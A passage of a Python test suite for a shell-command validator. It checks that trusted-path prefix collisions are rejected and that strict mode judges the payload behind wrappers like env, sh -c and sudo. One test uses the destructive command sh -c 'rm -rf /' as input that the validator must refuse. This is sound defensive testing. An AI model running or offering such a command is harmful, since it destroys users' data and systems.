        assert "Custom pattern" in reason

    def test_custom_trailing_nonword_benign_sibling_accepted(self):
        # empirically pinned: leading boundary still guards 'devil='
        v = _custom_only_validator()
        v.add_custom_pattern("evil=")
        valid, _reason = v.validate("run devil=1")
        assert valid is True

    def test_custom_leading_space_pattern_matches(self):
        """Custom-pattern loop does not strip(): a leading-space custom
        pattern was vacuous at the FRONT too (\\b before a space)."""
        v = _custom_only_validator()
        v.add_custom_pattern(" evil")
        valid, reason = v.validate("run evil x")
        assert valid is False
        assert "Custom pattern" in reason


class TestTrustedPathPrefixBoundary:
    """startswith(trusted) trusted sibling paths sharing a prefix."""

    def test_sibling_dir_collision_rejected(self):
        v = CommandValidator(policy=make_balanced_policy())
        valid, reason = v.validate("/usr/binfoo --evil")
        assert valid is False
        assert "not in trusted paths" in reason

    def test_trusted_dir_exact_child_accepted(self):
        v = CommandValidator(policy=make_balanced_policy())
        valid, _reason = v.validate("/usr/bin/ls -la")
        assert valid is True

    def test_binary_prefix_collision_rejected(self):
        policy = CommandPolicy(
            preset="balanced",
            allowed_commands=frozenset(),
            trusted_paths=frozenset(["/usr/bin/id"]),
            dangerous_patterns=frozenset(),
        )
        v = CommandValidator(policy=policy)
        valid, reason = v.validate("/usr/bin/idcat evil")
        assert valid is False
        assert "not in trusted paths" in reason

    def test_exact_trusted_binary_accepted(self):
        policy = CommandPolicy(
            preset="balanced",
            allowed_commands=frozenset(),
            trusted_paths=frozenset(["/usr/bin/id"]),
            dangerous_patterns=frozenset(),
        )
        v = CommandValidator(policy=policy)
        valid, _reason = v.validate("/usr/bin/id --help")
        assert valid is True


# ---------------------------------------------------------------------------
# Strict mode rules on the wrapper chain (#919, leg 5244)
# ---------------------------------------------------------------------------


class TestStrictWrapperChain:
    """Strict mode judges the chain the balanced walk resolves, not the first
    token: an allowlisted interpreter must not carry an unlisted payload.
    Every refusal cell here reddens when `_validate_strict` reverts to its
    first-token shape, and the admission cells keep a strict mode that
    refuses everything from passing."""

    def test_env_allowlist_does_not_carry_a_payload(self):
        policy = make_strict_policy(allowed_commands=["/usr/bin/env"])
        v = CommandValidator(policy=policy)

        valid, reason = v.validate("env sh -c '/opt/evil/x'")
        assert valid is False
        # the reason names the judged payload, not the wrapper
        assert "/opt/evil/x" in reason

    def test_shell_allowlist_does_not_carry_a_payload(self):
        policy = make_strict_policy(allowed_commands=["/usr/bin/sh"])
        v = CommandValidator(policy=policy)

        valid, reason = v.validate("sh -c '/opt/evil/x'")
        assert valid is False
        assert "/opt/evil/x" in reason

    def test_shell_payload_caught_by_dangerous_patterns_too(self):
        # layering cell: this one is refused upstream by the pattern gate in
        # both old and new shapes; the walk-level refusal is the cell above.
        policy = make_strict_policy(allowed_commands=["/usr/bin/sh"])
        v = CommandValidator(policy=policy)

        valid, reason = v.validate("sh -c 'rm -rf /'")
        assert valid is False
        assert "Dangerous pattern" in reason

    def test_allowlisted_binary_still_admitted(self):
        # the admission pair: a strict mode that refuses everything fails the
        # three cells above and is a different defect.
        policy = make_strict_policy(allowed_commands=["/usr/bin/ls"])
        v = CommandValidator(policy=policy)

        valid, _reason = v.validate("ls -la /tmp")
        assert valid is True

    def test_sudo_with_allowlisted_payload_admitted(self):
        policy = make_strict_policy(allowed_commands=["/usr/bin/sudo", "/usr/bin/ls"])
        v = CommandValidator(policy=policy)

        valid, _reason = v.validate("sudo /usr/bin/ls")
        assert valid is True

    def test_sudo_is_the_privilege_boundary_not_path_judged(self):
        # decision 2, pinned: sudo/su keep their balanced-mode shape — the
        # wrapper itself is the operator's privilege boundary and is not
        # path-checked; the payload behind it is judged against the allowlist.
        policy = make_strict_policy(allowed_commands=["/usr/bin/ls"])
        v = CommandValidator(policy=policy)

        valid, _reason = v.validate("sudo /usr/bin/ls")
        assert valid is True
        valid, reason = v.validate("sudo /opt/evil/x")
        assert valid is False
        assert "/opt/evil/x" in reason

    def test_non_sudo_wrapper_must_be_allowlisted_as_it_is_passed(self):
        # decision 2, pinned: env and the other walked wrappers are judged
        # where they stand, so an allowlisted payload does not smuggle a
        # wrapper the operator never listed.
        policy = make_strict_policy(allowed_commands=["/usr/bin/ls"])
        v = CommandValidator(policy=policy)

        valid, reason = v.validate("env /usr/bin/ls")
        assert valid is False
        assert "/usr/bin/env" in reason

    def test_allowlisted_wrapper_admits_only_with_allowlisted_payload(self):
        allowed = make_strict_policy(allowed_commands=["/usr/bin/env", "/usr/bin/ls"])
        v = CommandValidator(policy=allowed)
        valid, _reason = v.validate("env /usr/bin/ls")
        assert valid is True

        wrapper_only = make_strict_policy(allowed_commands=["/usr/bin/env"])
        v2 = CommandValidator(policy=wrapper_only)
        valid, reason = v2.validate("env /usr/bin/ls")
        assert valid is False
        assert "/usr/bin/ls" in reason

    def test_chain_deeper_than_the_bound_is_refused(self):
        # decision 1: unjudgeable is not explicitly allowed.
        policy = make_strict_policy(allowed_commands=["/usr/bin/env", "/usr/bin/ls"])
        v = CommandValidator(policy=policy)

        valid, reason = v.validate("env " * 12 + "/usr/bin/ls")
        assert valid is False
        assert "Cannot judge" in reason

    def test_untokenizable_command_is_refused(self):
        policy = make_strict_policy(allowed_commands=["/usr/bin/env"])
        v = CommandValidator(policy=policy)

        valid, reason = v.validate("env 'unbalanced")
        assert valid is False
        assert "Cannot judge" in reason

    @pytest.mark.parametrize("command", ["sudo", "su", "sudo -S"])
    def test_bare_wrapper_refusal_names_the_empty_case(self, command):
        # F1 (#919): a tokenizable, in-depth sudo/su that holds no command is
        # empty, not unjudgeable — the reason names that case exactly, and the
        # unjudgeable disjunction is not spent on it. The refusal itself is the
        # paired negative: a reason rename must never become an admission, so
        # this cell reddens if the case stops refusing, and the two disjunction
        # cells above redden if the new message swallows them.
        policy = make_strict_policy(allowed_commands=["/usr/bin/sudo", "/usr/bin/ls"])
        v = CommandValidator(policy=policy)

        valid, reason = v.validate(command)
        assert valid is False
        assert reason == "Bare sudo/su holds no command to judge"
        assert "Cannot judge" not in reason
